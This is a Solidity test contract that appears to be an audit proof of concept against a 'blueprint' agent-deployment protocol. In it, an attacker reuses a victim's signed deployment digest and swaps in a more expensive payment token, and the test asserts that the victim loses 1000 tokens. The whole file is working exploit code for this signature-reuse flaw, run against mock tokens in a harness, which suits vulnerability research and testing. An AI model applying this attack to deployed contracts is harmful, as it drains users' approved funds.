// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_225_L10_r1 is ExhibitHarness {
    MockERC20 expensiveToken;
    address victim;
    address attacker;
    uint256 constant VICTIM_PK = 0xA11CE;

    function exploit() internal override {
        victim = vm.addr(VICTIM_PK);
        attacker = address(0xBEEF);

        // Admin configures payment tokens: cheap mockToken and expensive token
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        expensiveToken = new MockERC20();
        blueprint.addPaymentAddress(address(expensiveToken));
        blueprint.setCreateAgentTokenCost(address(expensiveToken), 1000e18);

        // Victim funds and approves the protocol (normal setup)
        expensiveToken.mint(victim, 5000e18);
        vm.prank(victim);
        expensiveToken.approve(address(blueprint), type(uint256).max);

        // Victim signs a deployment digest (intended for cheap token / NFT path)
        bytes32 projectId = keccak256("proj");
        string memory base64Proposal = "proposal";
        string memory serverURL = "app.crestal.network";
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, base64Proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(expensiveToken));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        uint256 before = expensiveToken.balanceOf(victim);

        // Attacker reuses signature with substituted expensive tokenAddress
        vm.prank(attacker);
        blueprint.createAgentWithTokenWithSig(
            projectId, base64Proposal, address(0), serverURL, address(expensiveToken), sig
        );

        uint256 afterBal = expensiveToken.balanceOf(victim);
        assertEq(before - afterBal, 1000e18, "victim did not lose funds");
    }
}
